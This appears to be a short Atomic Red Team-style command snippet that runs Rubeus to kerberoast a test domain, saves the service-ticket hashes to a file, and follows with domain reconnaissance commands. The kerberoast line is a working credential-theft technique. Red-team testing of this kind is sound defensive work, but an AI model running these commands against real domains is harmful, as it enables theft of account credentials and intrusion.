
```
cd C:\AtomicRedTeam\ExternalPayloads
.\rubeus.exe kerberoast /domain:spr320.test /outfile:kerberoast_hashes.txt

systeminfo | Select-String "Domain"
nltest /dsgetdc:spr320.test
ipconfig /all | Select-String "DNS"

```
